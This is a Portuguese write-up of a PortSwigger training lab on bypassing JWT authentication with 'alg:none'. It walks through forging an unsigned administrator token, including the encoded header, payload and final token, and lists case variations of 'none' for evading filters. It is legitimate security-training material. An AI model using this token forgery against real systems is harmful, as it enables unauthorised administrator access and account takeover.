# Lab 02 — JWT Authentication Bypass via Flawed Signature Verification

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification
**Categoria:** JWT

## Objetivo
Usar o algoritmo `alg:none` para forjar um JWT sem assinatura e acessar o painel de admin para deletar Carlos.

## Vulnerabilidade
O servidor aceita tokens com algoritmo `none` (sem assinatura). Embora o padrão JWT especifique `none` como algoritmo válido para tokens não assinados, implementações em produção devem explicitamente rejeitar esse algoritmo. A biblioteca usada pelo servidor não o faz.

## Credenciais
- Conta própria: `wiener:peter`

## Passos para resolver
1. Fazer login com `wiener:peter`
2. Capturar o cookie de sessão JWT
3. Editar o header JWT:
   ```json
   {"alg": "none", "typ": "JWT"}
   ```
4. Editar o payload:
   ```json
   {"sub": "administrator"}
   ```
5. Remover a assinatura, mantendo o ponto final (estrutura: `HEADER.PAYLOAD.`)
6. Usar o token modificado para acessar `/admin`
7. Deletar Carlos via `/admin/delete?username=carlos`

## Payload / Exploit
```
// Header (Base64URL)
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

// Payload (Base64URL)  
eyJzdWIiOiJhZG1pbmlzdHJhdG9yIiwuLi59

// Token final (sem assinatura, ponto final mantido)
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbmlzdHJhdG9yIiwuLi59.
```

Variações de `none` a tentar caso a primeira seja bloqueada:
```
none
None
NONE
nOnE
```

## Por que funciona
O algoritmo `none` indica que o JWT não possui assinatura. A especificação RFC 7519 permite isso para cenários específicos (comunicação já segura por outros meios). Implementações vulneráveis aceitam `alg:none` sem validar se esse algoritmo deveria ser permitido, processando o payload sem verificação criptográfica. O ponto final deve ser mantido porque o formato JWT exige três segmentos separados por pontos — mesmo que o terceiro seja vazio.
